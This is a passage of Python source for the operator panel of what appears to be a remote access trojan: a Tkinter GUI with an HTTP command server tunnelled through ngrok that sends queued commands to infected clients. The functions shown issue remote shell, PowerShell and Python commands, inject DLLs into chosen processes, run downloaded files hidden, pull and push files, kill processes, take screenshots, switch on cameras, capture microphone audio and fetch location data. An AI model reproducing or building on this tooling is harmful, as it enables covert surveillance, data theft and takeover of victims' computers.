                                            self.server.chat_display.insert(tk.END, f"[{datetime.now().strftime('%H:%M:%S')}] Client: {msg}\n")
                                            self.server.chat_display.see(tk.END)
                                            self.server.chat_display.config(state=tk.DISABLED)
                                            self.server.log(f"💬 Client: {msg}", 'chat')
                                    except:
                                        pass
                            
                            self.send_response(200)
                            self.end_headers()
                            self.wfile.write(b'OK')
                            return
                        except:
                            pass
                    
                    if self.path == '/chat':
                        try:
                            content_length = int(self.headers['Content-Length'])
                            post_data = self.rfile.read(content_length)
                            data = json.loads(post_data.decode())
                            if 'msg' in data:
                                msg = f"Client: {data['msg']}"
                                self.server.chat_messages.append(msg)
                                self.server.client_logs.append(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")
                                try:
                                    self.server.chat_display.config(state=tk.NORMAL)
                                    self.server.chat_display.insert(tk.END, f"[{datetime.now().strftime('%H:%M:%S')}] {msg}\n")
                                    self.server.chat_display.see(tk.END)
                                    self.server.chat_display.config(state=tk.DISABLED)
                                except:
                                    pass
                                self.send_response(200)
                                self.end_headers()
                                self.wfile.write(b'OK')
                                return
                        except:
                            pass
                    
                    if self.path == '/voice':
                        try:
                            content_length = int(self.headers['Content-Length'])
                            post_data = self.rfile.read(content_length)
                            data = json.loads(post_data.decode())
                            if 'data' in data:
                                audio_bytes = base64.b64decode(data['data'])
                                file_path = save_audio_wav(audio_bytes, "admin_voice")
                                self.server.voice_file_path = file_path
                                self.server.log(f"🎤 Admin voice saved: {os.path.basename(file_path)}", 'voice')
                                self.send_response(200)
                                self.end_headers()
                                self.wfile.write(b'OK')
                                return
                        except:
                            pass
                    
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(b'OK')
            
            class CustomServer(socketserver.TCPServer):
                def __init__(self, addr, handler):
                    super().__init__(addr, handler)
                    self.client_connected = False
                    self.client_name = ""
                    self.pending_command = ""
                    self.files_dir = XSHARE_FOLDER
                    self.process_data = []
                    self.chat_messages = []
                    self.client_logs = []
                    self.chat_display = None
                    self.client_log_display = None
                    self.client_file_list = None
                    self.client_file_list2 = None
                    self.voice_file_path = None
                    self.gps_output = None
                    self.gps_status = None
                    self.output_area = None
                    self.ps_output = None
                    self.py_output = None
                    self.apps_list = None
                    self.browse_files = []
                    self.clients = {}
                    self.hs_folder = XSHARE_FOLDER
                    self.all_apps = []
                    self.exe_list = None
                    self.screenshot_preview = None
            
            with CustomServer(("", port), Handler) as self.httpd:
                self.httpd.chat_display = self.chat_display
                self.httpd.client_logs = self.client_logs
                self.httpd.client_log_display = self.client_log_display
                self.httpd.client_file_list = self.client_file_list
                self.httpd.client_file_list2 = self.client_file_list2
                self.httpd.gps_output = self.gps_output
                self.httpd.gps_status = self.gps_status
                self.httpd.output_area = self.output_area
                self.httpd.ps_output = self.ps_output
                self.httpd.py_output = self.py_output
                self.httpd.apps_list = self.apps_list
                self.httpd.browse_files = []
                self.httpd.clients = self.clients
                self.httpd.exe_list = self.exe_list
                self.httpd.hs_folder = XSHARE_FOLDER
                self.httpd.format_size = format_size
                self.httpd.screenshot_preview = self.screenshot_preview
                self.log(f"✅ HTTP Server running on port {port}")
                
                while self.server_running:
                    time.sleep(1)
                    if self.httpd.client_connected and not self.client_connected:
                        self.client_connected = True
                        self.client_name = self.httpd.client_name
                        self.client_status.config(text=f"🟢 Client: {self.client_name}", fg='green')
                        self.refresh_clients()
                        self.log(f"✅ Client connected: {self.client_name}")
                        self.log_client(f"Client connected: {self.client_name}")
                        self.refresh_client_files()
                    self.httpd.handle_request()
                
        except Exception as e:
            self.log(f"❌ Server error: {e}")
    
    def stop_server(self):
        try:
            if self.httpd:
                self.httpd.shutdown()
                self.httpd = None
            if self.ngrok_process:
                self.ngrok_process.terminate()
            
            self.server_running = False
            self.client_connected = False
            self.status_label.config(text="🔴 Offline", fg='red')
            self.start_btn.config(state=tk.NORMAL)
            self.stop_btn.config(state=tk.DISABLED)
            self.url_display.delete(0, tk.END)
            self.url_display.insert(0, "Start server")
            self.client_status.config(text="🔴 No Client", fg='red')
            self.client_combo.set("No Clients")
            self.log("⏹ Server stopped")
        except:
            pass
    
    # ========== COMMANDS ==========
    
    def send_command(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        cmd = self.cmd_entry.get().strip()
        if not cmd:
            return
        
        self.log(f">>> {cmd} -> {self.current_client}")
        self.log_client(f"Admin CMD: {cmd} on {self.current_client}")
        self.cmd_entry.delete(0, tk.END)
        if self.httpd:
            self.httpd.pending_command = f"CMD {cmd}|{self.current_client}"
        self.log("✅ Command sent!")
    
    def send_powershell(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        cmd = self.ps_entry.get().strip()
        if not cmd:
            return
        
        self.log(f"PS> {cmd} -> {self.current_client}", 'ps')
        self.log_client(f"Admin PS: {cmd} on {self.current_client}")
        self.ps_entry.delete(0, tk.END)
        if self.httpd:
            self.httpd.pending_command = f"PS {cmd}|{self.current_client}"
        self.log("✅ Command sent!", 'ps')
    
    def send_python(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        cmd = self.py_entry.get().strip()
        if not cmd:
            return
        
        self.log(f">>> {cmd} -> {self.current_client}", 'py')
        self.log_client(f"Admin PY: {cmd} on {self.current_client}")
        self.py_entry.delete(0, tk.END)
        if self.httpd:
            self.httpd.pending_command = f"PY {cmd}|{self.current_client}"
        self.log("✅ Command sent!", 'py')
    
    # ========== DLL INJECTION ==========
    
    def inject_dll(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        dll_path = self.dll_entry.get().strip()
        if not dll_path or not os.path.exists(dll_path):
            messagebox.showerror("Error", "Select a valid DLL file!")
            return
        
        target = self.pid_display.get().strip() or self.target_entry.get().strip()
        if not target or target == "PID":
            messagebox.showerror("Error", "Enter target PID or process name!")
            return
        
        pid = self.get_pid_from_target(target)
        if not pid:
            self.log(f"❌ Target not found: {target}", 'dll')
            messagebox.showerror("Error", f"Target not found: {target}")
            return
        
        with open(dll_path, 'rb') as f:
            dll_data = f.read()
        
        dll_name = os.path.basename(dll_path)
        file_path = os.path.join(self.files_dir, dll_name)
        with open(file_path, 'wb') as f:
            f.write(dll_data)
        
        dll_size = len(dll_data) / 1024
        download_url = f"{self.base_url}/files/{dll_name}"
        
        self.log(f"💉 DLL ({dll_size:.1f} KB) -> Target: {target} (PID: {pid}) on {self.current_client}", 'dll')
        self.log_client(f"DLL Injection: {dll_name} -> PID {pid} on {self.current_client}")
        
        cmd = f"INJECT_DLL {pid} {download_url}|{self.current_client}"
        if self.httpd:
            self.httpd.pending_command = cmd
        self.log(f"✅ Injection command sent!", 'dll')
    
    # ========== RUN FILE ==========
    
    def run_file_on_client(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        file_path = self.run_file_entry.get().strip()
        if not file_path or not os.path.exists(file_path):
            messagebox.showerror("Error", "Select a valid file (.exe/.py)!")
            return
        
        args = self.run_args_entry.get().strip()
        file_name = os.path.basename(file_path)
        
        with open(file_path, 'rb') as f:
            file_data = f.read()
        
        save_path = os.path.join(self.files_dir, file_name)
        with open(save_path, 'wb') as f:
            f.write(file_data)
        
        file_size = len(file_data) / 1024
        download_url = f"{self.base_url}/files/{file_name}"
        hidden = self.run_hidden_var.get() == 1
        
        self.log(f"🚀 File ({file_size:.1f} KB) -> {file_name} on {self.current_client}", 'run')
        self.log_client(f"Run File: {file_name} on {self.current_client}")
        
        cmd = f"RUN_FILE {download_url} {file_name} {args} {hidden}|{self.current_client}"
        if self.httpd:
            self.httpd.pending_command = cmd
        self.log(f"✅ Run command sent!", 'run')
    
    # ========== FILE TRANSFER ==========
    
    def upload_file(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        file_path = self.upload_entry.get().strip()
        if not file_path or not os.path.exists(file_path):
            messagebox.showerror("Error", "Select a valid file!")
            return
        
        file_name = os.path.basename(file_path)
        with open(file_path, 'rb') as f:
            file_data = f.read()
        
        save_path = os.path.join(self.files_dir, file_name)
        with open(save_path, 'wb') as f:
            f.write(file_data)
        
        file_size = len(file_data) / 1024
        download_url = f"{self.base_url}/files/{file_name}"
        hidden = self.upload_hidden.get() == 1
        
        self.log_transfer(f"⬆ Uploading {file_name} ({file_size:.1f} KB) to {self.current_client}")
        self.log_client(f"Upload: {file_name} to {self.current_client}")
        
        cmd = f"UPLOAD {download_url} {file_name} {hidden}|{self.current_client}"
        if self.httpd:
            self.httpd.pending_command = cmd
        
        start_time = time.time()
        time.sleep(0.5)
        elapsed = time.time() - start_time
        speed = file_size / elapsed if elapsed > 0 else 0
        self.upload_speed.config(text=f"Speed: {speed:.2f} KB/s")
        self.log_transfer(f"✅ Upload sent! Speed: {speed:.2f} KB/s")
    
    def browse_client_files(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        path = self.download_path_entry.get().strip()
        if not path:
            path = "C:\\"
        
        self.log_transfer(f"📂 Browsing client {self.current_client}: {path}")
        self.log_client(f"Browse: {path} on {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"BROWSE {path}|{self.current_client}"
    
    def on_client_file_select(self, event):
        selection = self.client_file_list.curselection()
        if selection:
            display = self.client_file_list.get(selection[0])
            parts = display.split()
            if parts:
                if parts[0] in ['📁', '📄']:
                    filename = parts[1] if len(parts) > 1 else display
                else:
                    filename = display.split(' | ')[0]
                path = self.download_path_entry.get().strip()
                full_path = os.path.join(path, filename)
                self.download_path_entry.delete(0, tk.END)
                self.download_path_entry.insert(0, full_path)
    
    def download_file(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        file_path = self.download_path_entry.get().strip()
        if not file_path:
            messagebox.showerror("Error", "Enter file path or select from list!")
            return
        
        self.log_transfer(f"⬇ Downloading: {file_path} from {self.current_client}")
        self.log_client(f"Download: {file_path} from {self.current_client}")
        
        cmd = f"DOWNLOAD {file_path}|{self.current_client}"
        if self.httpd:
            self.httpd.pending_command = cmd
        
        start_time = time.time()
        time.sleep(0.5)
        elapsed = time.time() - start_time
        self.download_speed.config(text=f"Speed: {0:.2f} KB/s")
        self.log_transfer(f"✅ Download initiated")
    
    # ========== PROCESSES ==========
    
    def refresh_processes(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            self.log("⚠️ No client selected")
            return
        
        self.log(f"🔄 Refreshing processes on {self.current_client}...")
        self.log_client(f"Admin requested process refresh on {self.current_client}")
        
        for item in self.process_tree.get_children():
            self.process_tree.delete(item)
        
        if self.httpd:
            self.httpd.pending_command = f"PROCESSES|{self.current_client}"
        
        def get_processes():
            time.sleep(3)
            try:
                if hasattr(self.httpd, 'process_data') and self.httpd.process_data:
                    for proc in self.httpd.process_data:
                        self.process_tree.insert('', tk.END, values=(
                            proc.get('pid', ''),
                            proc.get('name', ''),
                            f"{proc.get('cpu', 0):.1f}",
                            f"{proc.get('memory', 0):.1f}"
                        ))
                    self.log(f"✅ Loaded {len(self.httpd.process_data)} processes from {self.current_client}")
                else:
                    self.log("⚠️ No process data received")
            except Exception as e:
                self.log(f"❌ Error: {e}")
        
        threading.Thread(target=get_processes, daemon=True).start()
    
    def search_processes(self):
        search_text = self.search_entry.get().strip().lower()
        if not search_text:
            self.refresh_processes()
            return
        
        for item in self.process_tree.get_children():
            self.process_tree.delete(item)
        
        if hasattr(self.httpd, 'process_data') and self.httpd.process_data:
            for proc in self.httpd.process_data:
                if search_text in proc.get('name', '').lower():
                    self.process_tree.insert('', tk.END, values=(
                        proc.get('pid', ''),
                        proc.get('name', ''),
                        f"{proc.get('cpu', 0):.1f}",
                        f"{proc.get('memory', 0):.1f}"
                    ))
            self.log(f"🔍 Found {len(self.process_tree.get_children())} matching processes")
    
    def clear_search(self):
        self.search_entry.delete(0, tk.END)
        self.refresh_processes()
    
    def kill_process(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        selection = self.process_tree.selection()
        if not selection:
            messagebox.showerror("Error", "Select a process!")
            return
        
        pid = self.process_tree.item(selection[0])['values'][0]
        self.log(f"🗡 Killing PID: {pid} on {self.current_client}")
        self.log_client(f"Kill PID: {pid} on {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"KILL {pid}|{self.current_client}"
    
    # ========== SCREENSHOT ==========
    
    def capture_screenshot(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log(f"📸 Capturing client {self.current_client} screen...", 'screenshot')
        self.log_client(f"Admin requested screenshot from {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"SCREENSHOT|{self.current_client}"
        self.log("✅ Screenshot command sent!", 'screenshot')
    
    # ========== CAMERA ==========
    
    def camera_on(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log(f"📷 Turning camera ON on {self.current_client}...", 'camera')
        self.log_client(f"Admin turned camera ON on {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"CAMERA_ON|{self.current_client}"
        self.log("✅ Camera ON command sent!", 'camera')
    
    def camera_off(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log(f"📷 Turning camera OFF on {self.current_client}...", 'camera')
        self.log_client(f"Admin turned camera OFF on {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"CAMERA_OFF|{self.current_client}"
        self.log("✅ Camera OFF command sent!", 'camera')
    
    def camera_snapshot(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log(f"📸 Taking snapshot on {self.current_client}...", 'camera')
        self.log_client(f"Admin requested camera snapshot from {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"CAMERA_SNAPSHOT|{self.current_client}"
        self.log("✅ Snapshot command sent!", 'camera')
    
    # ========== VOICE ==========
    
    def admin_start_voice(self):
        self.log("🔴 Admin recording voice...", 'voice')
        self.admin_record_btn.config(state=tk.DISABLED)
        self.admin_stop_btn.config(state=tk.NORMAL)
        self.recording = True
        self.audio_data = []
        
        def record():
            try:
                self.audio_data = sd.rec(int(60 * 44100), samplerate=44100, channels=1, dtype='float32')
                sd.wait()
            except Exception as e:
                self.log(f"❌ Recording error: {e}", 'voice')
        
        threading.Thread(target=record, daemon=True).start()
        self.log("✅ Recording started...", 'voice')
    
    def admin_stop_voice(self):
        self.log("⏹ Stopping recording...", 'voice')
        self.recording = False
        self.admin_record_btn.config(state=tk.NORMAL)
        self.admin_stop_btn.config(state=tk.DISABLED)
        
        def stop_and_send():
            try:
                sd.stop()
                if self.audio_data is not None and len(self.audio_data) > 0:
                    if isinstance(self.audio_data, np.ndarray):
                        audio_bytes = (self.audio_data * 32767).astype(np.int16).tobytes()
                        audio_b64 = base64.b64encode(audio_bytes).decode('ascii')
                        size = len(audio_bytes) / 1024
                        self.log(f"🎤 Voice recorded ({size:.1f} KB)", 'voice')
                        
                        try:
                            response = requests.post(
                                f"{self.base_url}/voice",
                                json={"data": audio_b64},
                                timeout=30
                            )
                            if response.status_code == 200:
                                self.log("✅ Voice sent to client!", 'voice')
                                self.log_client(f"Voice sent to client ({size:.1f} KB)")
                            else:
                                self.log("❌ Failed to send voice", 'voice')
                        except Exception as e:
                            self.log(f"❌ Error sending voice: {e}", 'voice')
                    else:
                        self.log("⚠️ No voice data", 'voice')
                self.audio_data = []
            except Exception as e:
                self.log(f"❌ Voice error: {e}", 'voice')
        
        threading.Thread(target=stop_and_send, daemon=True).start()
        self.log("✅ Recording stopped!", 'voice')
    
    def play_voice(self):
        try:
            if hasattr(self.httpd, 'voice_file_path') and self.httpd.voice_file_path and os.path.exists(self.httpd.voice_file_path):
                os.startfile(self.httpd.voice_file_path)
                self.log("▶️ Voice opened in default player", 'voice')
            else:
                messagebox.showerror("Error", "No voice file to play!")
        except Exception as e:
            self.log(f"❌ Play error: {e}", 'voice')
    
    def client_start_voice(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log(f"🔴 Starting client audio capture on {self.current_client}...", 'voice')
        self.client_record_btn.config(state=tk.DISABLED)
        self.client_stop_btn.config(state=tk.NORMAL)
        self.log_client(f"Admin started client voice capture on {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"VOICE_START|{self.current_client}"
        self.log("✅ Client audio capture started!", 'voice')
    
    def client_stop_voice(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log(f"⏹ Stopping client audio capture on {self.current_client}...", 'voice')
        self.client_record_btn.config(state=tk.NORMAL)
        self.client_stop_btn.config(state=tk.DISABLED)
        self.log_client(f"Admin stopped client voice capture on {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"VOICE_STOP|{self.current_client}"
        self.log("✅ Client audio capture stopped!", 'voice')
    
    # ========== CHAT ==========
    
    def send_chat_message(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        msg = self.chat_entry.get().strip()
        if not msg:
            return
        
        self.chat_entry.delete(0, tk.END)
        
        self.chat_display.config(state=tk.NORMAL)
        self.chat_display.insert(tk.END, f"[{datetime.now().strftime('%H:%M:%S')}] Admin: {msg}\n")
        self.chat_display.see(tk.END)
        self.chat_display.config(state=tk.DISABLED)
        
        self.log(f"💬 Sending: {msg} to {self.current_client}", 'chat')
        self.log_client(f"Admin: {msg} to {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"CHAT {msg}|{self.current_client}"
        self.log("✅ Chat message sent!", 'chat')
    
    def refresh_client_logs(self):
        try:
            self.client_log_display.config(state=tk.NORMAL)
            self.client_log_display.delete(1.0, tk.END)
            for msg in self.client_logs[-500:]:
                self.client_log_display.insert(tk.END, f"{msg}\n")
            self.client_log_display.see(tk.END)
            self.client_log_display.config(state=tk.DISABLED)
            self.log("✅ Logs refreshed", 'chat')
        except:
            pass
    
    def clear_client_logs(self):
        try:
            self.client_logs = []
            self.client_log_display.config(state=tk.NORMAL)
            self.client_log_display.delete(1.0, tk.END)
            self.client_log_display.config(state=tk.DISABLED)
            self.log("🗑 Logs cleared", 'chat')
        except:
            pass
    
    def get_client_gps(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log(f"📍 Requesting client {self.current_client} GPS & IP info...", 'gps')
        self.gps_status.config(text=f"⏳ Fetching location for {self.current_client}...")
        if self.httpd:
            self.httpd.pending_command = f"GPS|{self.current_client}"
        self.log("✅ GPS request sent!", 'gps')
    
    def clear_console(self):
        self.output_area.delete(1.0, tk.END)
    
    def clear_ps(self):
        self.ps_output.delete(1.0, tk.END)
    
    def clear_py(self):
        self.py_output.delete(1.0, tk.END)

if __name__ == "__main__":
    root = tk.Tk()
    app = AdminPanel(root)
    root.mainloop()